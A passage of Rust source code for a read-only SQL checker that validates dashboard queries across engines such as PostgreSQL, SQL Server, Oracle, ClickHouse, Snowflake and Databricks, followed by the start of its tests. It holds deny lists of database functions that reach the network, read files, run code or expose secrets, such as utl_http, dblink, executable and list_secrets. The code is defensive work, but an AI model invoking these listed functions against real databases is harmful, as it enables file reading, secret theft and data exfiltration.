    let tag_len = rest.find(|c: char| !is_ident_char(c)).unwrap_or(rest.len());
    let tag = &rest[..tag_len];
    if !rest[tag_len..].starts_with('$') || tag.chars().next().is_some_and(|c| c.is_ascii_digit()) {
        return Ok(None);
    }
    let delimiter = format!("${tag}$");
    let body = start + delimiter.len();
    match sql[body..].find(&delimiter) {
        Some(p) => Ok(Some(body + p + delimiter.len())),
        None => reject("sql.unclosed_dollar_quote", "unclosed dollar-quoted string"),
    }
}

fn dialect(engine: Engine) -> Box<dyn Dialect> {
    match engine {
        Engine::Postgres | Engine::DataFusion => Box::new(PostgreSqlDialect {}),
        Engine::ClickHouse => Box::new(ClickHouseDialect {}),
        Engine::MySql => Box::new(MySqlDialect {}),
        Engine::Sqlite => Box::new(SQLiteDialect {}),
        Engine::MsSql => Box::new(MsSqlDialect {}),
        Engine::Oracle => Box::new(OracleDialect {}),
        Engine::BigQuery => Box::new(BigQueryDialect {}),
        Engine::Snowflake => Box::new(SnowflakeDialect {}),
        Engine::Databricks => Box::new(DatabricksDialect {}),
    }
}

fn mismatch() -> Rejected {
    Rejected::new("sql.check_mismatch", "the query could not be checked as it would run")
}

/// `check_statement` for a text that is sent: it has no comments but plain hints, and the parser
/// reads the same strings and quoted names in it as `quoted_at`, so it checked the text the engine
/// reads.
fn check_sent(sql: &str, engine: Engine) -> Result<(), Rejected> {
    check_statement(sql, engine)?;
    let dialect = dialect(engine);
    let tokens = Tokenizer::new(dialect.as_ref(), sql).tokenize_with_location().map_err(|_| mismatch())?;
    let hint = |text: &str| engine.has_hints() && text.strip_prefix('+').is_some_and(|t| plain_hint(t, engine).is_ok());
    let sent = tokens.iter().all(|token| match &token.token {
        Token::Whitespace(Whitespace::MultiLineComment(text)) => hint(text),
        Token::Whitespace(Whitespace::SingleLineComment { comment, .. }) => engine == Engine::Oracle && hint(comment),
        _ => true,
    });
    if sent && quoted_by_parser(sql, &tokens) == Some(quoted_parts(sql, engine)?) { Ok(()) } else { Err(mismatch()) }
}

/// The strings and quoted names of a text that is sent, as the engine reads them.
fn quoted_parts(sql: &str, engine: Engine) -> Result<Vec<Quoted>, Rejected> {
    let mut parts = Vec::new();
    let mut before = Before::default();
    let mut i = 0;
    while i < sql.len() {
        if let Some((end, hint)) = comment_at(sql, i, engine)? {
            if !hint {
                return Err(mismatch());
            }
            i = end;
        } else if let Some(part) = quoted_at(sql, i, engine, &mut before)? {
            parts.push(part);
            i = part.end;
        } else {
            i += sql[i..].chars().next().map_or(1, char::len_utf8);
        }
    }
    Ok(parts)
}

/// Where the strings and quoted names of a text stand, and which are names, as the statement check
/// reads them.
pub fn quoted_ranges(sql: &str, engine: Engine) -> Result<Vec<(std::ops::Range<usize>, bool)>, Rejected> {
    Ok(quoted_parts(sql, engine)?.into_iter().map(|part| (part.start..part.end, part.name)).collect())
}

/// The strings and quoted names of the same text, as the checker's parser reads them.
fn quoted_by_parser(sql: &str, tokens: &[TokenWithSpan]) -> Option<Vec<Quoted>> {
    let mut chars = sql.char_indices();
    let (mut line, mut column, mut byte) = (1, 1, 0);
    // The tokens stand one behind the other, so the text is read once.
    let mut byte_at = |to: Location| {
        while (line, column) != (to.line, to.column) {
            let (at, c) = chars.next()?;
            byte = at + c.len_utf8();
            (line, column) = if c == '\n' { (line + 1, 1) } else { (line, column + 1) };
        }
        Some(byte)
    };
    let mut parts = Vec::new();
    for token in tokens {
        let (start, end) = (byte_at(token.span.start)?, byte_at(token.span.end)?);
        let quote = match &token.token {
            Token::Whitespace(_) => None,
            Token::Word(word) if word.quote_style.is_some() => Some((0, true)),
            Token::DollarQuotedString(_) => Some((0, false)),
            // Whatever else holds a quote is a string, after its prefix.
            _ => sql[start..end].find(['\'', '"', '`']).map(|at| (at, false)),
        };
        if let Some((at, name)) = quote {
            parts.push(Quoted { start: start + at, end, name });
        }
    }
    Some(parts)
}

/// Exactly one `SELECT`/`WITH` without `INTO`, locking clauses, data-modifying parts or forbidden
/// functions.
pub fn check_statement(sql: &str, engine: Engine) -> Result<(), Rejected> {
    // Reading a sequence advances it. Refused by its words, before parsing, so it does not
    // depend on whether the parser knows the T-SQL form.
    let words = sql.to_ascii_lowercase().split_whitespace().collect::<Vec<_>>().join(" ");
    if engine == Engine::MsSql && words.contains("next value for") {
        return reject("sql.sequence", "NEXT VALUE FOR changes a sequence and is not allowed");
    }
    // Query hints (`OPTION (...)`, which can take table locks) are refused as a keyword token,
    // wherever the parser would put them; in strings, comments and quoted names (`[option]`) the
    // word is no token and does not count.
    let mut mssql_tokens = Vec::new();
    if engine == Engine::MsSql {
        mssql_tokens = Tokenizer::new(&MsSqlDialect {}, sql).tokenize().map_err(|e| {
            Rejected::new("sql.parse_error", format!("the query could not be checked: {e}")).with("detail", e)
        })?;
        if tsql::reads_a_sequence(&mssql_tokens) {
            return reject("sql.sequence", "NEXT VALUE FOR changes a sequence and is not allowed");
        }
        let hint = mssql_tokens
            .iter()
            .any(|t| matches!(t, Token::Word(w) if w.keyword == Keyword::OPTION && w.quote_style.is_none()));
        if hint {
            return reject("sql.query_hint", "query hints (OPTION (...)) are not allowed");
        }
        if let ControlFlow::Break(rejected) = tsql::names_without_schema(&mssql_tokens) {
            return Err(rejected);
        }
    }
    // Oracle: `seq.NEXTVAL` advances a sequence, and `seq.CURRVAL` belongs to it. Refused as a word,
    // wherever it stands, as the parser reads `seq.NEXTVAL` as a plain column; in strings, comments
    // and quoted names the word is no token and does not count.
    if engine == Engine::Oracle {
        let tokens = Tokenizer::new(&OracleDialect {}, sql).tokenize().map_err(|e| {
            Rejected::new("sql.parse_error", format!("the query could not be checked: {e}")).with("detail", e)
        })?;
        let sequence = tokens
            .iter()
            .any(|t| matches!(t, Token::Word(w) if w.quote_style.is_none() && oracle_sequence_word(&w.value)));
        if sequence {
            return reject("sql.sequence", "NEXTVAL and CURRVAL use a sequence and are not allowed");
        }
    }
    let unreadable = |e: ParserError| {
        Rejected::new("sql.parse_error", format!("the query could not be checked: {e}")).with("detail", e)
    };
    let dialect = dialect(engine);
    let mut parser = Parser::new(dialect.as_ref()).try_with_sql(sql).map_err(unreadable)?;
    let statements = parser.parse_statements().map_err(unreadable)?;
    // Text left over is an error.
    let rest = parser.peek_token();
    if rest.token != Token::EOF {
        return Err(unreadable(ParserError::ParserError(format!("Expected: end of statement, found: {rest}"))));
    }
    let [statement] = statements.as_slice() else {
        return if statements.is_empty() {
            reject("sql.empty", "the query is empty")
        } else {
            reject("sql.multiple_statements", "only one statement is allowed")
        };
    };
    if !matches!(statement, Statement::Query(_)) {
        return reject("sql.not_select", "only SELECT and WITH queries are allowed");
    }
    // The words come last, so a refusal names the clause where it can.
    let checked = match statement.visit(&mut ReadOnlyCheck { engine }) {
        ControlFlow::Continue(()) => tsql::tokens(&mssql_tokens),
        refused => refused,
    };
    match checked {
        ControlFlow::Break(rejected) => Err(rejected),
        ControlFlow::Continue(()) => Ok(()),
    }
}

struct ReadOnlyCheck {
    engine: Engine,
}

/// The only SQL Server table hints a read may carry: reads without locks, and index and plan
/// choices.
const ALLOWED_MSSQL_HINTS: &[&str] = &["nolock", "readuncommitted", "index", "noexpand", "forceseek"];

/// The alias of any table factor, whatever its kind (table, derived table, function, OPENJSON,
/// pivot, nested join and the rest), so a hint list behind an alias is seen everywhere.
fn factor_alias(factor: &TableFactor) -> Option<&TableAlias> {
    match factor {
        TableFactor::Table { alias, .. }
        | TableFactor::Derived { alias, .. }
        | TableFactor::TableFunction { alias, .. }
        | TableFactor::Function { alias, .. }
        | TableFactor::UNNEST { alias, .. }
        | TableFactor::JsonTable { alias, .. }
        | TableFactor::OpenJsonTable { alias, .. }
        | TableFactor::NestedJoin { alias, .. }
        | TableFactor::Pivot { alias, .. }
        | TableFactor::Unpivot { alias, .. }
        | TableFactor::MatchRecognize { alias, .. }
        | TableFactor::XmlTable { alias, .. }
        | TableFactor::SemanticView { alias, .. } => alias.as_ref(),
        _ => None,
    }
}

/// The reserved words of Transact-SQL (Microsoft's list "Reserved keywords"), in lower case. None
/// of them names a column or table without quotes. The list also has DISK, DUMP, LOAD, PRECISION
/// and SECURITYAUDIT, which SQL Server takes as names.
pub const MSSQL_RESERVED: &[&str] = &[
    "add",
    "all",
    "alter",
    "and",
    "any",
    "as",
    "asc",
    "authorization",
    "backup",
    "begin",
    "between",
    "break",
    "browse",
    "bulk",
    "by",
    "cascade",
    "case",
    "check",
    "checkpoint",
    "close",
    "clustered",
    "coalesce",
    "collate",
    "column",
    "commit",
    "compute",
    "constraint",
    "contains",
    "containstable",
    "continue",
    "convert",
    "create",
    "cross",
    "current",
    "current_date",
    "current_time",
    "current_timestamp",
    "current_user",
    "cursor",
    "database",
    "dbcc",
    "deallocate",
    "declare",
    "default",
    "delete",
    "deny",
    "desc",
    "distinct",
    "distributed",
    "double",
    "drop",
    "else",
    "end",
    "errlvl",
    "escape",
    "except",
    "exec",
    "execute",
    "exists",
    "exit",
    "external",
    "fetch",
    "file",
    "fillfactor",
    "for",
    "foreign",
    "freetext",
    "freetexttable",
    "from",
    "full",
    "function",
    "goto",
    "grant",
    "group",
    "having",
    "holdlock",
    "identity",
    "identity_insert",
    "identitycol",
    "if",
    "in",
    "index",
    "inner",
    "insert",
    "intersect",
    "into",
    "is",
    "join",
    "key",
    "kill",
    "left",
    "like",
    "lineno",
    "merge",
    "national",
    "nocheck",
    "nonclustered",
    "not",
    "null",
    "nullif",
    "of",
    "off",
    "offsets",
    "on",
    "open",
    "opendatasource",
    "openquery",
    "openrowset",
    "openxml",
    "option",
    "or",
    "order",
    "outer",
    "over",
    "percent",
    "pivot",
    "plan",
    "primary",
    "print",
    "proc",
    "procedure",
    "public",
    "raiserror",
    "read",
    "readtext",
    "reconfigure",
    "references",
    "replication",
    "restore",
    "restrict",
    "return",
    "revert",
    "revoke",
    "right",
    "rollback",
    "rowcount",
    "rowguidcol",
    "rule",
    "save",
    "schema",
    "select",
    "semantickeyphrasetable",
    "semanticsimilaritydetailstable",
    "semanticsimilaritytable",
    "session_user",
    "set",
    "setuser",
    "shutdown",
    "some",
    "statistics",
    "system_user",
    "table",
    "tablesample",
    "textsize",
    "then",
    "to",
    "top",
    "tran",
    "transaction",
    "trigger",
    "truncate",
    "try_convert",
    "tsequal",
    "union",
    "unique",
    "unpivot",
    "update",
    "updatetext",
    "use",
    "user",
    "values",
    "varying",
    "view",
    "waitfor",
    "when",
    "where",
    "while",
    "with",
    "writetext",
];

/// Reserved words of SQL Server need brackets as names.
fn reserved(name: &str) -> Rejected {
    let message = format!("{name} is a reserved word of SQL Server; write [{name}] to use it as a name");
    Rejected::new("sql.reserved_alias", message).with("name", name)
}

/// Every SQL Server table hint word, to recognize the old hint form `t (TABLOCKX)` among the
/// arguments of a table-valued function call.
const MSSQL_HINT_WORDS: &[&str] = &[
    "nolock",
    "readuncommitted",
    "holdlock",
    "nowait",
    "paglock",
    "readcommitted",
    "readcommittedlock",
    "readpast",
    "repeatableread",
    "rowlock",
    "serializable",
    "snapshot",
    "tablock",
    "tablockx",
    "updlock",
    "xlock",
    "noexpand",
    "forceseek",
    "forcescan",
    "keepidentity",
    "keepdefaults",
    "ignore_constraints",
    "ignore_triggers",
];

/// The name of a table hint: `TABLOCKX`, or `INDEX` in `INDEX(ix)`.
fn hint_name(hint: &Expr) -> String {
    match hint {
        Expr::Identifier(ident) => ident.value.to_ascii_lowercase(),
        Expr::Function(f) => last_name_part(&f.name).unwrap_or_default(),
        // `INDEX = ix`, the other spelling of `INDEX(ix)`.
        Expr::BinaryOp { left, op: BinaryOperator::Eq, .. } if matches!(**left, Expr::Identifier(_)) => hint_name(left),
        other => other.to_string().to_ascii_lowercase(),
    }
}

fn last_name_part(name: &ObjectName) -> Option<String> {
    match name.0.last()? {
        ObjectNamePart::Identifier(ident) => Some(ident.value.to_ascii_lowercase()),
        ObjectNamePart::Function(f) => Some(f.name.value.to_ascii_lowercase()),
    }
}

/// Families of functions refused by prefix: directory listings, statistics resets, advisory locks, replication
/// slots and origins (creating, dropping, consuming changes), backups and WAL replay.
const FORBIDDEN_PREFIXES: &[&str] = &[
    // Directory listings: pg_ls_dir, pg_ls_logdir, pg_ls_waldir and those added later
    // (pg_ls_replslotdir, pg_ls_logicalsnapdir, ...).
    "pg_ls_",
    "pg_stat_reset",
    "pg_advisory",
    "pg_try_advisory",
    "pg_create_",
    "pg_drop_",
    "pg_copy_",
    "pg_logical_slot_",
    "pg_replication_origin",
    "pg_backup_",
    "pg_wal_replay_",
    "lo_",
    "dblink",
    // pgsql-http, also functions it may add later.
    "http_",
];

/// ClickHouse functions (in lower case) that read files, reach other servers or run programs.
/// `readonly=1` refuses most of them already (they need temporary tables); this is the second
/// line, and keeps the refusal readable.
const CLICKHOUSE_FORBIDDEN_FUNCTIONS: &[&str] = &[
    "file",
    "filecluster",
    "url",
    "urlcluster",
    "s3",
    "s3cluster",
    "gcs",
    "azureblobstorage",
    "azureblobstoragecluster",
    "hdfs",
    "hdfscluster",
    "remote",
    "remotesecure",
    "cluster",
    "clusterallreplicas",
    "mysql",
    "postgresql",
    "mongodb",
    "redis",
    "sqlite",
    "jdbc",
    "odbc",
    "executable",
    "executablepool",
    "input",
    "deltalake",
    "deltalakecluster",
    "deltalakeazure",
    "deltalakelocal",
    "deltalakes3",
    "hudi",
    "hudicluster",
    "iceberg",
    "icebergs3",
    "icebergazure",
    "iceberghdfs",
    "iceberglocal",
    "icebergcluster",
    "icebergs3cluster",
    "icebergazurecluster",
    "iceberghdfscluster",
    "oss",
    "cosn",
    "s3queue",
    "azurequeue",
    "paimon",
    "ytsaurus",
    "arrowflight",
    "kafka",
];

/// Oracle packages, types and functions (lower case) that reach the network or files, run SQL
/// or code given as text, keep state outside the query or act on other sessions. Matched on
/// every part of a name. The read-only transaction and a read-only login stay the boundary.
const ORACLE_FORBIDDEN: &[&str] = &[
    "utl_http",
    "utl_tcp",
    "utl_smtp",
    "utl_mail",
    "utl_inaddr",
    "utl_file",
    "utl_url",
    "dbms_ldap",
    "dbms_network_acl_admin",
    "dbms_cloud",
    "dbms_xmlgen",
    "dbms_xmlquery",
    "dbms_xmlstore",
    "dbms_xslprocessor",
    "dbms_sql",
    "dbms_java",
    "dbms_scheduler",
    "dbms_job",
    "dbms_lock",
    "dbms_pipe",
    "dbms_alert",
    "dbms_aq",
    "dbms_aqadm",
    "dbms_session",
    "dbms_system",
    "dbms_backup_restore",
    "dbms_advisor",
    "httpuritype",
    "dburitype",
    "xdburitype",
    "uritype",
    "bfilename",
    "sys_xmlgen",
];

/// BigQuery functions (in lower case) that query other servers (federated queries) or call
/// remote models.
const BIGQUERY_FORBIDDEN_FUNCTIONS: &[&str] = &[
    "external_query",
    "generate_text",
    "generate_embedding",
    "generate_table",
    "generate",
    "generate_bool",
    "generate_double",
    "generate_int",
    "understand_text",
    "transcribe",
    "process_document",
    "annotate_image",
];

/// Snowflake functions (in lower case) that read files on stages or hand out links to them.
/// `SYSTEM$...` functions are refused by their `$` (`sql.dollar_in_name`).
const SNOWFLAKE_FORBIDDEN_FUNCTIONS: &[&str] = &[
    "get_presigned_url",
    "build_scoped_file_url",
    "build_stage_file_url",
    "get_stage_location",
    "infer_schema",
    "generate_column_description",
    // Cortex (SNOWFLAKE.CORTEX.*), which calls AI models. TRANSLATE is also an ordinary string
    // function, so it is refused only where it is a Cortex name (`snowflake_function_refused`).
    "complete",
    "try_complete",
    "summarize",
    "sentiment",
    "extract_answer",
    "classify_text",
    "embed_text_768",
    "embed_text_1024",
    "parse_document",
    "count_tokens",
    "finetune",
    "summarize_agg",
    "entity_sentiment",
];

/// Whether a Snowflake function name is refused beyond the list: any part with a `$` (the
/// `SYSTEM$` functions, also in double quotes, where the scanner does not see the `$`), any
/// function in the `CORTEX` schema, and every `AI_` function.
fn snowflake_function_refused(name: &ObjectName) -> bool {
    let parts: Vec<String> = name
        .0
        .iter()
        .map(|p| match p {
            ObjectNamePart::Identifier(ident) => ident.value.to_ascii_lowercase(),
            ObjectNamePart::Function(f) => f.name.value.to_ascii_lowercase(),
        })
        .collect();
    let last = parts.last().map(String::as_str).unwrap_or("");
    parts.iter().any(|p| p.contains('$') || p.starts_with("system$"))
        || parts.iter().rev().skip(1).any(|p| p == "cortex")
        || last.starts_with("ai_")
}

/// Databricks functions (in lower case) that read files and streams, send HTTP requests, read
/// secrets or call model endpoints. `ai_` functions are refused by prefix.
const DATABRICKS_FORBIDDEN_FUNCTIONS: &[&str] = &[
    "read_files",
    "read_kafka",
    "read_kinesis",
    "read_pubsub",
    "read_pulsar",
    "read_statestore",
    "cloud_files_state",
    "http_request",
    "secret",
    "try_secret",
    "list_secrets",
    "remote_query",
    "vector_search",
    // Calls Java methods on the warehouse (Spark's reflection functions).
    "java_method",
    "reflect",
    "try_reflect",
];

/// Databricks reads files when a table is named by a format and a path, as in
/// ``parquet.`/data/x` ``.
const DATABRICKS_FILE_FORMATS: &[&str] =
    &["parquet", "delta", "json", "csv", "text", "orc", "avro", "binaryfile", "xml", "file", "tsv"];

fn engine_forbids(engine: Engine, n: &str) -> bool {
    match engine {
        Engine::ClickHouse => CLICKHOUSE_FORBIDDEN_FUNCTIONS.contains(&n),
        Engine::BigQuery => BIGQUERY_FORBIDDEN_FUNCTIONS.contains(&n),
        Engine::Snowflake => SNOWFLAKE_FORBIDDEN_FUNCTIONS.contains(&n),
        Engine::Databricks => DATABRICKS_FORBIDDEN_FUNCTIONS.contains(&n) || n.starts_with("ai_"),
        _ => false,
    }
}

/// Refuses a forbidden function, by name. Only function calls are checked (a table called `edit`
/// is fine), and the PostgreSQL prefix families only on PostgreSQL.
fn forbidden(name: &ObjectName, engine: Engine) -> ControlFlow<Rejected> {
    let by_prefix = |n: &str| engine == Engine::Postgres && FORBIDDEN_PREFIXES.iter().any(|p| n.starts_with(p));
    // Oracle's packages are named by any part (`SYS.UTL_HTTP.REQUEST`), not the last.
    if engine == Engine::Oracle {
        let parts = name.0.iter().map(|p| match p {
            ObjectNamePart::Identifier(ident) => ident.value.to_ascii_lowercase(),
            ObjectNamePart::Function(f) => f.name.value.to_ascii_lowercase(),
        });
        for part in parts {
            if ORACLE_FORBIDDEN.contains(&part.as_str()) {
                let message = format!("{part} is not allowed: it reaches files, other servers or runs SQL as text");
                return ControlFlow::Break(Rejected::new("sql.function_not_allowed", message).with("name", part));
            }
        }
    }
    if engine == Engine::Snowflake && snowflake_function_refused(name) {
        let n = name.to_string();
        let message = format!("{n} is not allowed: it acts on the account or calls AI models");
        return ControlFlow::Break(Rejected::new("sql.function_not_allowed", message).with("name", n));
    }
    match last_name_part(name) {
        Some(n) if FORBIDDEN_FUNCTIONS.contains(&n.as_str()) || by_prefix(&n) || engine_forbids(engine, &n) => {
            let message = format!("{n} is not allowed: it reaches files, other servers or other sessions");
            ControlFlow::Break(Rejected::new("sql.function_not_allowed", message).with("name", n))
        }
        _ => ControlFlow::Continue(()),
    }
}

impl Visitor for ReadOnlyCheck {
    type Break = Rejected;

    fn pre_visit_statement(&mut self, statement: &Statement) -> ControlFlow<Rejected> {
        // Also reached for statements nested in a query, such as `WITH d AS (DELETE ...)`.
        if matches!(statement, Statement::Query(_)) {
            ControlFlow::Continue(())
        } else {
            ControlFlow::Break(Rejected::new("sql.not_select", "only SELECT and WITH queries are allowed"))
        }
    }

    fn pre_visit_query(&mut self, query: &Query) -> ControlFlow<Rejected> {
        if !query.locks.is_empty() {
            return ControlFlow::Break(Rejected::new(
                "sql.locking_clause",
                "locking clauses (FOR UPDATE, FOR SHARE) are not allowed",
            ));
        }
        if matches!(*query.body, SetExpr::Insert(_) | SetExpr::Update(_) | SetExpr::Delete(_) | SetExpr::Merge(_)) {
            return ControlFlow::Break(Rejected::new("sql.not_select", "only SELECT and WITH queries are allowed"));
        }
        // ClickHouse: `SETTINGS` would change the limits Kalzit sets, `FORMAT` the answer Kalzit
        // reads.
        if query.settings.is_some() {
            return ControlFlow::Break(Rejected::new("sql.settings_clause", "SETTINGS clauses are not allowed"));
        }
        if query.format_clause.is_some() {
            return ControlFlow::Break(Rejected::new(
                "sql.format_clause",
                "FORMAT clauses are not allowed; Kalzit chooses the result format",
            ));
        }
        if self.engine == Engine::MsSql { tsql::query(query) } else { ControlFlow::Continue(()) }
    }

    fn pre_visit_select(&mut self, select: &Select) -> ControlFlow<Rejected> {
        if select.into.is_some() {
            return ControlFlow::Break(Rejected::new("sql.select_into", "SELECT ... INTO is not allowed"));
        }
        if self.engine == Engine::MsSql { tsql::select(select) } else { ControlFlow::Continue(()) }
    }

    fn pre_visit_table_factor(&mut self, factor: &TableFactor) -> ControlFlow<Rejected> {
        // `FROM LATERAL f(...)` and `FROM f(...)` are table factors, not expressions.
        if self.engine == Engine::MsSql {
            // `FROM t OPTION (TABLE HINT (t, TABLOCKX))` and `FROM t x (TABLOCKX)` parse as
            // aliases with a column list; T-SQL has no such column lists on tables, so a query
            // hint or an old-style table hint is behind them.
            if let Some(alias) = factor_alias(factor) {
                if alias.name.value.eq_ignore_ascii_case("option") && alias.name.quote_style.is_none() {
                    return ControlFlow::Break(Rejected::new(
                        "sql.query_hint",
                        "query hints (OPTION (...)) are not allowed",
                    ));
                }
                // A column list naming only harmless hints is the old form of `WITH (NOLOCK)`.
                let hinted = alias.columns.iter().any(|c| {
                    let name = c.name.value.to_ascii_lowercase();
                    c.data_type.is_some()
                        || (MSSQL_HINT_WORDS.contains(&name.as_str()) && !ALLOWED_MSSQL_HINTS.contains(&name.as_str()))
                });
                if hinted {
                    let message = format!(
                        "the table hints after {} are not allowed; write WITH (NOLOCK) instead",
                        alias.name.value
                    );
                    return ControlFlow::Break(
                        Rejected::new("sql.legacy_table_hint", message).with("alias", &alias.name.value),
                    );
                }
            }
        }
        if let TableFactor::Table { with_hints, args, .. } = factor
            && self.engine == Engine::MsSql
        {
            // Hints written `WITH (...)` and the old form `t (TABLOCKX)`, which parses like
            // table function arguments.
            let mut hints: Vec<String> = with_hints.iter().map(hint_name).collect();
            if let Some(args) = args {
                hints.extend(
                    args.args
                        .iter()
                        .map(|a| a.to_string().to_ascii_lowercase())
                        .filter(|a| MSSQL_HINT_WORDS.contains(&a.as_str())),
                );
            }
            if let Some(bad) = hints.iter().find(|h| !ALLOWED_MSSQL_HINTS.contains(&h.as_str())) {
                let message = format!(
                    "the table hint {bad} is not allowed; only NOLOCK, READUNCOMMITTED, INDEX, NOEXPAND and FORCESEEK are"
                );
                return ControlFlow::Break(Rejected::new("sql.table_hint", message).with("hint", bad));
            }
        }
        if let TableFactor::Table { name, .. } = factor
            && self.engine == Engine::Databricks
            && let [ObjectNamePart::Identifier(format), ObjectNamePart::Identifier(path)] = name.0.as_slice()
            && path.quote_style == Some('`')
            && DATABRICKS_FILE_FORMATS.contains(&format.value.to_ascii_lowercase().as_str())
        {
            let message = format!("{} reads files directly and is not allowed; query a table", name);
            return ControlFlow::Break(Rejected::new("sql.path_table", message).with("name", name));
        }
        if self.engine == Engine::MsSql {
            tsql::table_factor(factor)?;
        }
        // Table functions such as OPENROWSET(...) appear here, with arguments; plain table and
        // view names are not function calls and are not checked.
        match factor {
            TableFactor::Function { name, .. } => forbidden(name, self.engine),
            TableFactor::Table { name, args: Some(_), .. } => forbidden(name, self.engine),
            _ => ControlFlow::Continue(()),
        }
    }

    fn pre_visit_expr(&mut self, expr: &Expr) -> ControlFlow<Rejected> {
        if self.engine == Engine::MsSql {
            tsql::expr(expr)?;
        }
        match expr {
            Expr::Function(f) => forbidden(&f.name, self.engine),
            // The second line behind the token scan: `seq.NEXTVAL` parses as a compound identifier.
            Expr::CompoundIdentifier(parts)
                if self.engine == Engine::Oracle && parts.last().is_some_and(|p| oracle_sequence_word(&p.value)) =>
            {
                ControlFlow::Break(Rejected::new(
                    "sql.sequence",
                    "NEXTVAL and CURRVAL use a sequence and are not allowed",
                ))
            }
            _ => ControlFlow::Continue(()),
        }
    }
}

/// The interval between points: the requested one, or the time range divided by the points the
/// panel can show, rounded up to a familiar step.
pub fn interval_ms(range: TimeRange, requested: Option<u64>, max_data_points: Option<u32>) -> u64 {
    /// Steps people read at a glance, in milliseconds.
    const STEPS: &[u64] = &[
        1,
        2,
        5,
        10,
        20,
        50,
        100,
        200,
        500,
        1_000,
        2_000,
        5_000,
        10_000,
        15_000,
        30_000,
        60_000,
        120_000,
        300_000,
        600_000,
        900_000,
        1_800_000,
        3_600_000,
        7_200_000,
        10_800_000,
        21_600_000,
        43_200_000,
        86_400_000,
        604_800_000,
    ];
    const DEFAULT_POINTS: u64 = 1_000;
    if let Some(ms) = requested.filter(|ms| *ms > 0) {
        return ms;
    }
    let span = range.to.saturating_sub(range.from).max(0) as u64;
    let points = max_data_points.map_or(DEFAULT_POINTS, |p| u64::from(p.max(1)));
    let raw = span.div_ceil(points).max(1);
    STEPS.iter().copied().find(|s| *s >= raw).unwrap_or(raw)
}

/// `30s`, `5m`, `1h`, `250ms`: the interval as text for engines without an interval type.
pub fn format_interval(ms: i64) -> String {
    for (unit, size) in [("d", 86_400_000), ("h", 3_600_000), ("m", 60_000), ("s", 1_000)] {
        if ms >= size && ms % size == 0 {
            return format!("{}{unit}", ms / size);
        }
    }
    format!("{ms}ms")
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    const ALL: [Engine; 4] = [Engine::Postgres, Engine::MySql, Engine::Sqlite, Engine::MsSql];
    const EVERY: [Engine; 10] = [
        Engine::Postgres,
        Engine::MySql,
        Engine::Sqlite,
        Engine::MsSql,
        Engine::ClickHouse,
        Engine::DataFusion,
        Engine::Oracle,
        Engine::BigQuery,
        Engine::Snowflake,
        Engine::Databricks,
    ];

    fn ctx(vars: &BTreeMap<String, Value>) -> Context<'_> {
        Context {
            range: TimeRange { from: 1_000, to: 61_000 },
            interval_ms: 30_000,
            variables: vars,
            identifiers: None,
            identifier_variables: None,
            filters: &[],
            column_types: None,
        }
    }

    fn rejected(sql: &str, engine: Engine) -> String {
        let vars = BTreeMap::new();
        match prepare(sql, engine, &ctx(&vars)) {
            Err(rejected) => rejected.message,
            Ok(p) => panic!("{engine:?} accepted {sql}: {p:?}"),
        }
    }

    fn accepted(sql: &str, engine: Engine) -> Prepared {
        let vars = BTreeMap::from([("land".to_string(), json!("Österreich")), ("ids".to_string(), json!([1, 2, 3]))]);
        prepare(sql, engine, &ctx(&vars)).unwrap_or_else(|e| panic!("{engine:?} rejected {sql}: {e}"))
    }

    /// A release holds for another value only where the statement compares with it.
    #[test]
    fn a_variable_is_a_value_where_rows_are_compared_with_it() {
        let value = |sql: &str, engine| only_a_value(&serde_json::json!({ "sql": sql }), engine, "x");
        for sql in [
            "SELECT * FROM kunden WHERE ort = $x AND $__filter",
            "SELECT * FROM kunden WHERE (ort IN ($x) OR $x = '') AND lower(name) LIKE '%' || lower($x) || '%'",
            "SELECT * FROM kunden k JOIN orte o ON o.id = k.ort WHERE NOT o.hoehe BETWEEN $x AND 9 LIMIT $x",
            "WITH a AS (SELECT * FROM kunden WHERE id < $x) SELECT * FROM a UNION ALL SELECT * FROM b WHERE id > $x",
            "SELECT ort, count(*) FROM (SELECT * FROM kunden WHERE ort = $x) k GROUP BY ort HAVING ort <> $x",
            "SELECT * FROM kunden WHERE id IN (SELECT id FROM gut WHERE art = $x)",
            "SELECT ${y:identifier}, $y FROM kunden -- $x",
        ] {
            assert!(value(sql, Engine::Postgres), "{sql}");
        }
        for sql in [
            "SELECT * FROM ${x:identifier} WHERE ort = $x",
            "SELECT * FROM lese($x)",
            "SELECT * FROM lese((SELECT t FROM namen WHERE art = $x))",
            "SELECT query_to_xml($x, true, false, '') FROM kunden",
            "SELECT CASE WHEN ort = $x THEN name ELSE gehalt END FROM kunden",
            "SELECT * FROM kunden WHERE tableoid = $x",
            "SELECT * FROM kunden WHERE id = geheim($x)",
            "SELECT * FROM kunden WHERE id = (SELECT max(id) FROM lese($x))",
            "SELECT * FROM kunden WHERE id IN (SELECT id FROM lese($x))",
            "SELECT * FROM kunden ORDER BY $x",
            "SELECT * FROM kunden WHERE ort = $x AND",
        ] {
            assert!(!value(sql, Engine::Postgres), "{sql}");
        }
        for (sql, engine) in [
            ("SELECT * FROM a LEFT JOIN b ON b.id = a.id AND b.ort = $x", Engine::Postgres),
            ("SELECT * FROM a WHERE ort = $x AND tag >= current_date AND zeit < now()", Engine::Postgres),
            ("SELECT * FROM a WHERE zeit > date_sub(utc_timestamp(), INTERVAL $x DAY) LIMIT $x", Engine::MySql),
            ("SELECT TOP ($x) * FROM a WHERE zeit < getdate()", Engine::MsSql),
            ("SELECT * FROM a ORDER BY id OFFSET $x ROWS FETCH NEXT $x ROWS ONLY", Engine::MsSql),
            ("SELECT * FROM a WHERE zeit < SYSDATE FETCH FIRST $x ROWS ONLY", Engine::Oracle),
            ("SELECT * FROM a WHERE ort = $x AND tag = today()", Engine::ClickHouse),
        ] {
            assert!(value(sql, engine), "{sql}");
        }
        for (sql, engine) in [
            ("SELECT * FROM a JOIN lese($x) b ON b.id = a.id", Engine::Postgres),
            ("SELECT * FROM a JOIN b ON geheim($x) = b.id", Engine::Postgres),
            ("SELECT * FROM a JOIN b ON b.id = (SELECT max(id) FROM lese($x))", Engine::Postgres),
            ("SELECT * FROM a WHERE zeit < now() AND id = geheim(now(), $x)", Engine::Postgres),
            ("SELECT * FROM a LIMIT geheim($x)", Engine::Postgres),
            ("SELECT * FROM a LIMIT (SELECT gehalt FROM b WHERE id = $x)", Engine::Postgres),
            ("SELECT * FROM a LIMIT 5 OFFSET $x + 1", Engine::Postgres),
            ("SELECT TOP (geheim($x)) * FROM a", Engine::MsSql),
            ("SELECT * FROM a ORDER BY id OFFSET 0 ROWS FETCH NEXT (SELECT $x) ROWS ONLY", Engine::MsSql),
